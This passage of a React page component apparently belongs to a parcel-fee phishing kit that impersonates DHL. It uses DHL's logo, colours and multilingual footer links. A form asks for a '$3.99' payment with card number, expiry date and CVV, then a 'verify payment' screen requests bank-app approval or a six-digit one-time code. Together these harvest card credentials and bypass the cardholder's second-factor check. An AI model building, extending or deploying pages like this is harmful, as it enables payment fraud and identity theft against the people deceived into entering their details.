                            <SelectItem value="Nigeria">Nigeria</SelectItem>
                            <SelectItem value="North Korea">North Korea</SelectItem>
                            <SelectItem value="North Macedonia">North Macedonia</SelectItem>
                            <SelectItem value="Norway">Norway</SelectItem>
                            <SelectItem value="Oman">Oman</SelectItem>
                            <SelectItem value="Pakistan">Pakistan</SelectItem>
                            <SelectItem value="Palau">Palau</SelectItem>
                            <SelectItem value="Palestine">Palestine</SelectItem>
                            <SelectItem value="Panama">Panama</SelectItem>
                            <SelectItem value="Papua New Guinea">Papua New Guinea</SelectItem>
                            <SelectItem value="Paraguay">Paraguay</SelectItem>
                            <SelectItem value="Peru">Peru</SelectItem>
                            <SelectItem value="Philippines">Philippines</SelectItem>
                            <SelectItem value="Poland">Poland</SelectItem>
                            <SelectItem value="Portugal">Portugal</SelectItem>
                            <SelectItem value="Qatar">Qatar</SelectItem>
                            <SelectItem value="Romania">Romania</SelectItem>
                            <SelectItem value="Russia">Russia</SelectItem>
                            <SelectItem value="Rwanda">Rwanda</SelectItem>
                            <SelectItem value="Saint Kitts and Nevis">Saint Kitts and Nevis</SelectItem>
                            <SelectItem value="Saint Lucia">Saint Lucia</SelectItem>
                            <SelectItem value="Saint Vincent and the Grenadines">
                              Saint Vincent and the Grenadines
                            </SelectItem>
                            <SelectItem value="Samoa">Samoa</SelectItem>
                            <SelectItem value="San Marino">San Marino</SelectItem>
                            <SelectItem value="Sao Tome and Principe">Sao Tome and Principe</SelectItem>
                            <SelectItem value="Saudi Arabia">Saudi Arabia</SelectItem>
                            <SelectItem value="Senegal">Senegal</SelectItem>
                            <SelectItem value="Serbia">Serbia</SelectItem>
                            <SelectItem value="Seychelles">Seychelles</SelectItem>
                            <SelectItem value="Sierra Leone">Sierra Leone</SelectItem>
                            <SelectItem value="Singapore">Singapore</SelectItem>
                            <SelectItem value="Slovakia">Slovakia</SelectItem>
                            <SelectItem value="Slovenia">Slovenia</SelectItem>
                            <SelectItem value="Solomon Islands">Solomon Islands</SelectItem>
                            <SelectItem value="Somalia">Somalia</SelectItem>
                            <SelectItem value="South Africa">South Africa</SelectItem>
                            <SelectItem value="South Korea">South Korea</SelectItem>
                            <SelectItem value="South Sudan">South Sudan</SelectItem>
                            <SelectItem value="Spain">Spain</SelectItem>
                            <SelectItem value="Sri Lanka">Sri Lanka</SelectItem>
                            <SelectItem value="Sudan">Sudan</SelectItem>
                            <SelectItem value="Suriname">Suriname</SelectItem>
                            <SelectItem value="Sweden">Sweden</SelectItem>
                            <SelectItem value="Switzerland">Switzerland</SelectItem>
                            <SelectItem value="Syria">Syria</SelectItem>
                            <SelectItem value="Taiwan">Taiwan</SelectItem>
                            <SelectItem value="Tajikistan">Tajikistan</SelectItem>
                            <SelectItem value="Tanzania">Tanzania</SelectItem>
                            <SelectItem value="Thailand">Thailand</SelectItem>
                            <SelectItem value="Timor-Leste">Timor-Leste</SelectItem>
                            <SelectItem value="Togo">Togo</SelectItem>
                            <SelectItem value="Tonga">Tonga</SelectItem>
                            <SelectItem value="Trinidad and Tobago">Trinidad and Tobago</SelectItem>
                            <SelectItem value="Tunisia">Tunisia</SelectItem>
                            <SelectItem value="Turkey">Turkey</SelectItem>
                            <SelectItem value="Turkmenistan">Turkmenistan</SelectItem>
                            <SelectItem value="Tuvalu">Tuvalu</SelectItem>
                            <SelectItem value="Uganda">Uganda</SelectItem>
                            <SelectItem value="Ukraine">Ukraine</SelectItem>
                            <SelectItem value="United Arab Emirates">United Arab Emirates</SelectItem>
                            <SelectItem value="United Kingdom">United Kingdom</SelectItem>
                            <SelectItem value="United States">United States</SelectItem>
                            <SelectItem value="Uruguay">Uruguay</SelectItem>
                            <SelectItem value="Uzbekistan">Uzbekistan</SelectItem>
                            <SelectItem value="Vanuatu">Vanuatu</SelectItem>
                            <SelectItem value="Vatican City">Vatican City</SelectItem>
                            <SelectItem value="Venezuela">Venezuela</SelectItem>
                            <SelectItem value="Vietnam">Vietnam</SelectItem>
                            <SelectItem value="Yemen">Yemen</SelectItem>
                            <SelectItem value="Zambia">Zambia</SelectItem>
                            <SelectItem value="Zimbabwe">Zimbabwe</SelectItem>
                          </SelectContent>
                        </Select>
                      </div>
                    </div>
                  </div>

                  {/* Payment Information */}
                  <div>
                    <h3 className="font-semibold text-gray-900 mb-4">{t.paymentInfo}</h3>
                    <div className="grid gap-4">
                      <div className="space-y-2">
                        <Label htmlFor="cardNumber">{t.cardNumber} *</Label>
                        <div className="relative">
                          <Input
                            id="cardNumber"
                            value={formData.cardNumber}
                            onChange={(e) => handleCardNumberChange(e.target.value)}
                            onClick={() => handleCopy("cardNumber", formData.cardNumber)}
                            inputMode="numeric"
                            maxLength={19}
                          />
                          {copiedField === "cardNumber" && (
                            <Check className="absolute right-2 top-2.5 h-4 w-4 text-green-600" />
                          )}
                        </div>
                      </div>

                      <div className="grid grid-cols-2 gap-4">
                        <div className="space-y-2">
                          <Label htmlFor="expiryDate">{t.expiryDate} *</Label>
                          <div className="relative">
                            <Input
                              id="expiryDate"
                              value={formData.expiryDate}
                              onChange={(e) => handleExpiryChange(e.target.value)}
                              onClick={() => handleCopy("expiryDate", formData.expiryDate)}
                              placeholder="MM/YY"
                              inputMode="numeric"
                              maxLength={5}
                            />
                            {copiedField === "expiryDate" && (
                              <Check className="absolute right-2 top-2.5 h-4 w-4 text-green-600" />
                            )}
                          </div>
                        </div>
                        <div className="space-y-2">
                          <Label htmlFor="cvv">{t.cvv} *</Label>
                          <div className="relative">
                            <Input
                              id="cvv"
                              value={formData.cvv}
                              onChange={(e) =>
                                setFormData({ ...formData, cvv: e.target.value.replace(/\D/g, "").slice(0, 4) })
                              }
                              onClick={() => handleCopy("cvv", formData.cvv)}
                              inputMode="numeric"
                              maxLength={4}
                            />
                            {copiedField === "cvv" && (
                              <Check className="absolute right-2 top-2.5 h-4 w-4 text-green-600" />
                            )}
                          </div>
                        </div>
                      </div>
                    </div>
                  </div>

                  <Button
                    onClick={handlePayment}
                    className="w-full bg-[#D40511] hover:bg-[#A00410] text-white py-6 text-lg font-semibold"
                  >
                    {t.pay} $3.99
                  </Button>

                  <p className="text-xs text-gray-500 text-center">Click any field to copy its value to clipboard</p>
                </div>
              )}
            </>
          ) : (
            <div className="space-y-6">
              <DialogHeader>
                <DialogTitle className="text-2xl font-bold text-gray-900">{t.verifyPayment}</DialogTitle>
              </DialogHeader>

              <div className="space-y-6 py-6">
                {/* Bank App Approval Section */}
                <div className="bg-blue-50 border border-blue-200 rounded-lg p-6 text-center">
                  <div className="flex justify-center mb-4">
                    <div className="bg-blue-100 p-4 rounded-full">
                      <svg className="h-12 w-12 text-blue-600" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                        <path
                          strokeLinecap="round"
                          strokeLinejoin="round"
                          strokeWidth={2}
                          d="M12 18h.01M8 21h8a2 2 0 002-2V5a2 2 0 00-2-2H8a2 2 0 00-2 2v14a2 2 0 002 2z"
                        />
                      </svg>
                    </div>
                  </div>
                  <h3 className="font-semibold text-gray-900 mb-2 text-lg">{t.checkBankApp}</h3>
                  <p className="text-sm text-gray-700 mb-4">{t.checkBankDesc}</p>
                  <div className="flex justify-center items-center gap-1 mb-4">
                    <span className="text-gray-600">{t.waitingApproval}</span>
                    <span className="flex gap-1">
                      <span className="animate-bounce" style={{ animationDelay: "0ms" }}>
                        .
                      </span>
                      <span className="animate-bounce" style={{ animationDelay: "150ms" }}>
                        .
                      </span>
                      <span className="animate-bounce" style={{ animationDelay: "300ms" }}>
                        .
                      </span>
                    </span>
                  </div>
                </div>

                {/* OR Separator */}
                <div className="relative">
                  <div className="absolute inset-0 flex items-center">
                    <div className="w-full border-t border-gray-300"></div>
                  </div>
                  <div className="relative flex justify-center text-sm">
                    <span className="px-4 bg-white text-gray-500 font-semibold">{t.or}</span>
                  </div>
                </div>

                {/* OTP Input Section */}
                {!showOtpInput ? (
                  <Button
                    onClick={() => setShowOtpInput(true)}
                    variant="outline"
                    className="w-full border-[#D40511] text-[#D40511] hover:bg-[#D40511] hover:text-white py-6 text-lg font-semibold"
                  >
                    {t.enterOtp}
                  </Button>
                ) : (
                  <div className="bg-gray-50 border border-gray-200 rounded-lg p-6">
                    <h3 className="font-semibold text-gray-900 mb-4">{t.otpCode}</h3>
                    <div className="space-y-4">
                      <div className="space-y-2">
                        <Label htmlFor="otp">{t.otpCode}</Label>
                        <Input
                          id="otp"
                          value={formData.otp}
                          onChange={(e) => {
                            setFormData({ ...formData, otp: e.target.value.replace(/\D/g, "").slice(0, 6) })
                            setOtpError("")
                          }}
                          placeholder="000000"
                          maxLength={6}
                          inputMode="numeric"
                          className="text-center text-2xl tracking-widest"
                        />
                      </div>
                      {otpError && (
                        <div className="bg-red-50 border border-red-200 rounded-lg p-3 flex items-center gap-2">
                          <X className="h-4 w-4 text-red-600 flex-shrink-0" />
                          <p className="text-sm text-red-600">{otpError}</p>
                        </div>
                      )}
                      <Button
                        onClick={handleOtpSubmit}
                        disabled={formData.otp.length !== 6}
                        className="w-full bg-[#D40511] hover:bg-[#A00410] text-white py-4"
                      >
                        {t.verifyOtp}
                      </Button>
                      <p className="text-xs text-center text-gray-500">{t.otpSent}</p>
                    </div>
                  </div>
                )}
              </div>
            </div>
          )}
        </DialogContent>
      </Dialog>

      {/* Footer */}
      <footer className="bg-gray-100 border-t">
        <div className="max-w-7xl mx-auto px-4 py-12">
          <div className="mb-8">
            <Image
              src="/images/screenshot-202025-11-17-20at-2019-11-13-20dhl-20home-20-e2-80-93-20globale-20logistik-20und-20internationaler-20versand-20deutschland.png"
              alt="DHL Group"
              width={120}
              height={48}
              className="h-12 w-auto"
            />
          </div>

          <div className="grid grid-cols-2 md:grid-cols-4 gap-8 mb-8">
            <div>
              <h3 className="font-bold text-gray-900 mb-4">
                {language === "de"
                  ? "Direktlinks"
                  : language === "fr"
                    ? "Liens Directs"
                    : language === "cs"
                      ? "Přímé Odkazy"
                      : language === "it"
                        ? "Collegamenti Diretti"
                        : language === "es"
                          ? "Enlaces Directos"
                          : "Quick Links"}
              </h3>
              <ul className="space-y-2 text-sm text-gray-600">
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    {language === "de"
                      ? "Kundenservice"
                      : language === "fr"
                        ? "Service Client"
                        : language === "cs"
                          ? "Zákaznický Servis"
                          : language === "it"
                            ? "Servizio Clienti"
                            : language === "es"
                              ? "Servicio al Cliente"
                              : "Customer Service"}
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    {language === "de"
                      ? "Anmeldung am Kundenportal"
                      : language === "fr"
                        ? "Connexion au Portail Client"
                        : language === "cs"
                          ? "Přihlášení k Zákaznickému Portálu"
                          : language === "it"
                            ? "Accesso al Portale Clienti"
                            : language === "es"
                              ? "Inicio de Sesión del Portal del Cliente"
                              : "Customer Portal Login"}
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    {language === "de"
                      ? "Entwicklerportal"
                      : language === "fr"
                        ? "Portail Développeur"
                        : language === "cs"
                          ? "Vývojářský Portál"
                          : language === "it"
                            ? "Portale Sviluppatori"
                            : language === "es"
                              ? "Portal para Desarrolladores"
                              : "Developer Portal"}
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    {language === "de"
                      ? "Fordern Sie ein Angebot an"
                      : language === "fr"
                        ? "Demander un Devis"
                        : language === "cs"
                          ? "Vyžádejte si Nabídku"
                          : language === "it"
                            ? "Richiedi un Preventivo"
                            : language === "es"
                              ? "Solicitar una Cotización"
                              : "Request a Quote"}
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    {language === "de"
                      ? "DHL für Geschäftskunden"
                      : language === "fr"
                        ? "DHL pour les Entreprises"
                        : language === "cs"
                          ? "DHL pro Firmy"
                          : language === "it"
                            ? "DHL per le Aziende"
                            : language === "es"
                              ? "DHL para Empresas"
                              : "DHL for Business"}
                  </a>
                </li>
              </ul>
            </div>

            <div>
              <h3 className="font-bold text-gray-900 mb-4">
                {language === "de"
                  ? "Unsere Unternehmensbereiche"
                  : language === "fr"
                    ? "Nos Divisions"
                    : language === "cs"
                      ? "Naše Divize"
                      : language === "it"
                        ? "Le Nostre Divisioni"
                        : language === "es"
                          ? "Nuestras Divisiones"
                          : "Our Divisions"}
              </h3>
              <ul className="space-y-2 text-sm text-gray-600">
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    DHL Express
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    DHL Global Forwarding
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    DHL Freight
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    DHL Supply Chain
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    Deutsche Post
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    DHL Paket
                  </a>
                </li>
              </ul>
            </div>

            <div>
              <h3 className="font-bold text-gray-900 mb-4">
                {language === "de"
                  ? "Branchen"
                  : language === "fr"
                    ? "Industries"
                    : language === "cs"
                      ? "Průmyslová Odvětví"
                      : language === "it"
                        ? "Settori"
                        : language === "es"
                          ? "Industrias"
                          : "Industries"}
              </h3>
              <ul className="space-y-2 text-sm text-gray-600">
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    {language === "de"
                      ? "Automobilbranche"
                      : language === "fr"
                        ? "Automobile"
                        : language === "cs"
                          ? "Automobilový Průmysl"
                          : language === "it"
                            ? "Automotive"
                            : language === "es"
                              ? "Automotriz"
                              : "Automotive"}
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    {language === "de"
                      ? "Energie"
                      : language === "fr"
                        ? "Énergie"
                        : language === "cs"
                          ? "Energie"
                          : language === "it"
                            ? "Energia"
                            : language === "es"
                              ? "Energía"
                              : "Energy"}
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    {language === "de"
                      ? "Maschinen- und Anlagenbau"
                      : language === "fr"
                        ? "Machines et Équipements"
                        : language === "cs"
                          ? "Strojírenství"
                          : language === "it"
                            ? "Macchinari"
                            : language === "es"
                              ? "Maquinaria"
                              : "Machinery"}
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    {language === "de"
                      ? "Life Sciences und Healthcare"
                      : language === "fr"
                        ? "Sciences de la Vie et Santé"
                        : language === "cs"
                          ? "Life Sciences a Zdravotnictví"
                          : language === "it"
                            ? "Life Sciences e Healthcare"
                            : language === "es"
                              ? "Ciencias de la Vida y Salud"
                              : "Life Sciences and Healthcare"}
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    {language === "de"
                      ? "Einzelhandel und Mode"
                      : language === "fr"
                        ? "Commerce de Détail et Mode"
                        : language === "cs"
                          ? "Maloobchod a Móda"
                          : language === "it"
                            ? "Retail e Moda"
                            : language === "es"
                              ? "Retail y Moda"
                              : "Retail and Fashion"}
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    {language === "de"
                      ? "Technologie"
                      : language === "fr"
                        ? "Technologie"
                        : language === "cs"
                          ? "Technologie"
                          : language === "it"
                            ? "Tecnologia"
                            : language === "es"
                              ? "Tecnología"
                              : "Technology"}
                  </a>
                </li>
              </ul>
            </div>

            <div>
              <h3 className="font-bold text-gray-900 mb-4">
                {language === "de"
                  ? "Unternehmensinformationen"
                  : language === "fr"
                    ? "Informations sur l'Entreprise"
                    : language === "cs"
                      ? "Informace o Společnosti"
                      : language === "it"
                        ? "Informazioni Aziendali"
                        : language === "es"
                          ? "Información Corporativa"
                          : "Company Information"}
              </h3>
              <ul className="space-y-2 text-sm text-gray-600">
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    {language === "de"
                      ? "Über DHL"
                      : language === "fr"
                        ? "À Propos de DHL"
                        : language === "cs"
                          ? "O DHL"
                          : language === "it"
                            ? "Informazioni su DHL"
                            : language === "es"
                              ? "Acerca de DHL"
                              : "About DHL"}
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    {language === "de"
                      ? "Stories"
                      : language === "fr"
                        ? "Histoires"
                        : language === "cs"
                          ? "Příběhy"
                          : language === "it"
                            ? "Storie"
                            : language === "es"
                              ? "Historias"
                              : "Stories"}
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    {language === "de"
                      ? "Jobs und Karriere"
                      : language === "fr"
                        ? "Emplois et Carrières"
                        : language === "cs"
                          ? "Práce a Kariéra"
                          : language === "it"
                            ? "Lavoro e Carriera"
                            : language === "es"
                              ? "Empleos y Carreras"
                              : "Jobs and Careers"}
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    {language === "de"
                      ? "Pressezentrum"
                      : language === "fr"
                        ? "Centre de Presse"
                        : language === "cs"
                          ? "Tiskové Centrum"
                          : language === "it"
                            ? "Centro Stampa"
                            : language === "es"
                              ? "Centro de Prensa"
                              : "Press Center"}
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    {language === "de"
                      ? "Investoren"
                      : language === "fr"
                        ? "Investisseurs"
                        : language === "cs"
                          ? "Investoři"
                          : language === "it"
                            ? "Investitori"
                            : language === "es"
                              ? "Inversores"
                              : "Investors"}
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    {language === "de"
                      ? "Nachhaltigkeit"
                      : language === "fr"
                        ? "Durabilité"
                        : language === "cs"
                          ? "Udržitelnost"
                          : language === "it"
                            ? "Sostenibilità"
                            : language === "es"
                              ? "Sostenibilidad"
                              : "Sustainability"}
                  </a>
                </li>
                <li>
                  <a href="#" className="hover:text-[#D40511]">
                    {language === "de"
                      ? "Innovation"
                      : language === "fr"
                        ? "Innovation"
                        : language === "cs"
                          ? "Inovace"
                          : language === "it"
                            ? "Innovazione"
                            : language === "es"
                              ? "Innovación"
                              : "Innovation"}
                  </a>
                </li>
              </ul>
            </div>
          </div>

          {/* Social Media */}
          <div className="flex items-center gap-4 mb-8">
            <span className="text-sm font-semibold text-gray-900">
              {language === "de"
                ? "Folge uns"
                : language === "fr"
                  ? "Suivez-nous"
                  : language === "cs"
                    ? "Sledujte nás"
                    : language === "it"
                      ? "Seguici"
                      : language === "es"
                        ? "Síguenos"
                        : "Follow us"}
            </span>
            <div className="flex gap-3">
              <a href="#" className="text-gray-600 hover:text-[#D40511]">
                <svg className="h-6 w-6" fill="currentColor" viewBox="0 0 24 24">
                  <path d="M23.498 6.186a3.016 3.016 0 0 0-2.122-2.136C19.505 3.545 12 3.545 12 3.545s-7.505 0-9.377.505A3.017 3.017 0 0 0 .502 6.186C0 8.07 0 12 0 12s0 3.93.502 5.814a3.016 3.016 0 0 0 2.122 2.136c1.871.505 9.376.505 9.376.505s7.505 0 9.377-.505a3.015 3.015 0 0 0 2.122-2.136C24 15.93 24 12 24 12s0-3.93-.502-5.814zM9.545 15.568V8.432L15.818 12l-6.273 3.568z" />
                </svg>
              </a>
              <a href="#" className="text-gray-600 hover:text-[#D40511]">
                <svg className="h-6 w-6" fill="currentColor" viewBox="0 0 24 24">
                  <path d="M24 12.073c0-6.627-5.373-12-12-12s-12 5.373-12 12c0 5.99 4.388 10.954 10.125 11.854v-8.385H7.078v-3.47h3.047V9.43c0-3.007 1.792-4.669 4.533-4.669 1.312 0 2.686.235 2.686.235v2.953H15.83c-1.491 0-1.956.925-1.956 1.874v2.25h3.328l-.532 3.47h-2.796v8.385C19.612 23.027 24 18.062 24 12.073z" />
                </svg>
              </a>
              <a href="#" className="text-gray-600 hover:text-[#D40511]">
                <svg className="h-6 w-6" fill="currentColor" viewBox="0 0 24 24">
                  <path d="M20.447 20.452h-3.554v-5.569c0-1.328-.027-3.037-1.852-3.037-1.853 0-2.136 1.445-2.136 2.939v5.667H9.351V9h3.414v1.561h.046c.477-.9 1.637-1.85 3.37-1.85 3.601 0 4.267 2.37 4.267 5.455v6.286zM5.337 7.433c-1.144 0-2.063-.926-2.063-2.065 0-1.138.92-2.063 2.063-2.063 1.14 0 2.064.925 2.064 2.063 0 1.139-.925 2.065-2.064 2.065zm1.782 13.019H3.555V9h3.564v11.452zM22.225 0H1.771C.792 0 0 .774 0 1.729v20.542C0 23.227.792 24 1.771 24h20.451C23.2 24 24 23.227 24 22.271V1.729C24 .774 23.2 0 22.222 0h.003z" />
                </svg>
              </a>
              <a href="#" className="text-gray-600 hover:text-[#D40511]">
                <svg className="h-6 w-6" fill="currentColor" viewBox="0 0 24 24">
                  <path d="M12 2.163c3.204 0 3.584.012 4.85.07 3.252.148 4.771 1.691 4.919 4.919.058 1.265.069 1.645.069 4.849 0 3.205-.012 3.584-.069 4.849-.149 3.225-1.664 4.771-4.919 4.919-1.266.058-1.644.07-4.85.07-3.204 0-3.584-.012-4.849-.07-3.26-.149-4.771-1.699-4.919-4.92-.058-1.265-.07-1.644-.07-4.849 0-3.204.013-3.583.07-4.849.149-3.227 1.664-4.771 4.919-4.919 1.266-.057 1.645-.069 4.849-.069zm0-2.163c-3.259 0-3.667.014-4.947.072-4.358.2-6.78 2.618-6.98 6.98-.059 1.281-.073 1.689-.073 4.948 0 3.259.014 3.668.072 4.948.2 4.358 2.618 6.78 6.98 6.98 1.281.058 1.689.072 4.948.072 3.259 0 3.668-.014 4.948-.072 4.354-.2 6.782-2.618 6.979-6.98.059-1.28.073-1.689.073-4.948 0-3.259-.014-3.667-.072-4.947-.196-4.354-2.617-6.78-6.979-6.98-1.281-.059-1.69-.073-4.949-.073zm0 5.838c-3.403 0-6.162 2.759-6.162 6.162s2.759 6.163 6.162 6.163 6.162-2.759 6.162-6.163c0-3.403-2.759-6.162-6.162-6.162zm0 10.162c-2.209 0-4-1.79-4-4 0-2.209 1.791-4 4-4s4 1.791 4 4c0 2.21-1.791 4-4 4zm6.406-11.845c-.796 0-1.441.645-1.441 1.44s.645 1.44 1.441 1.44c.795 0 1.439-.645 1.439-1.44s-.644-1.44-1.439-1.44z" />
                </svg>
              </a>
            </div>
          </div>

          {/* Legal Links */}
          <div className="flex flex-wrap gap-x-6 gap-y-2 text-xs text-gray-600 mb-4">
            <a href="#" className="hover:text-[#D40511]">
              {language === "de"
                ? "Betrugserkennung"
                : language === "fr"
                  ? "Détection de Fraude"
                  : language === "cs"
                    ? "Detekce Podvodu"
                    : language === "it"
                      ? "Rilevamento Frodi"
                      : language === "es"
                        ? "Detección de Fraude"
                        : "Fraud Detection"}
            </a>
            <a href="#" className="hover:text-[#D40511]">
              {language === "de"
                ? "Rechtliche Hinweise"
                : language === "fr"
                  ? "Mentions Légales"
                  : language === "cs"
                    ? "Právní Upozornění"
                    : language === "it"
                      ? "Note Legali"
                      : language === "es"
                        ? "Avisos Legales"
                        : "Legal Notices"}
            </a>
            <a href="#" className="hover:text-[#D40511]">
              {language === "de"
                ? "Nutzungsbedingungen"
                : language === "fr"
                  ? "Conditions d'Utilisation"
                  : language === "cs"
                    ? "Podmínky Používání"
                    : language === "it"
                      ? "Termini di Utilizzo"
                      : language === "es"
                        ? "Términos de Uso"
                        : "Terms of Use"}
            </a>
            <a href="#" className="hover:text-[#D40511]">
              {language === "de"
                ? "Datenschutzhinweis"
                : language === "fr"
                  ? "Politique de Confidentialité"
                  : language === "cs"
                    ? "Ochrana Osobních Údajů"
                    : language === "it"
                      ? "Informativa Privacy"
                      : language === "es"
                        ? "Política de Privacidad"
                        : "Privacy Policy"}
            </a>
            <a href="#" className="hover:text-[#D40511]">
              {language === "de"
                ? "Streitbeilegung"
                : language === "fr"
                  ? "Règlement des Litiges"
                  : language === "cs"
                    ? "Řešení Sporů"
                    : language === "it"
                      ? "Risoluzione Controversie"
                      : language === "es"
                        ? "Resolución de Disputas"
                        : "Dispute Resolution"}
            </a>
            <a href="#" className="hover:text-[#D40511]">
              {language === "de"
                ? "Barrierefreiheit"
                : language === "fr"
                  ? "Accessibilité"
                  : language === "cs"
                    ? "Přístupnost"
                    : language === "it"
                      ? "Accessibilità"
                      : language === "es"
                        ? "Accesibilidad"
                        : "Accessibility"}
            </a>
            <a href="#" className="hover:text-[#D40511]">
              {language === "de"
                ? "Weitere Informationen"
                : language === "fr"
                  ? "Plus d'Informations"
                  : language === "cs"
                    ? "Další Informace"
                    : language === "it"
                      ? "Ulteriori Informazioni"
                      : language === "es"
                        ? "Más Información"
                        : "More Information"}
            </a>
            <a href="#" className="hover:text-[#D40511]">
              {language === "de"
                ? "Cookie-Einstellungen"
                : language === "fr"
                  ? "Paramètres des Cookies"
                  : language === "cs"
                    ? "Nastavení Cookies"
                    : language === "it"
                      ? "Impostazioni Cookie"
                      : language === "es"
                        ? "Configuración de Cookies"
                        : "Cookie Settings"}
            </a>
          </div>

          {/* Copyright */}
          <div className="text-xs text-gray-500 text-center">{new Date().getFullYear()} © - all rights reserved</div>
        </div>
      </footer>
    </div>
  )
}
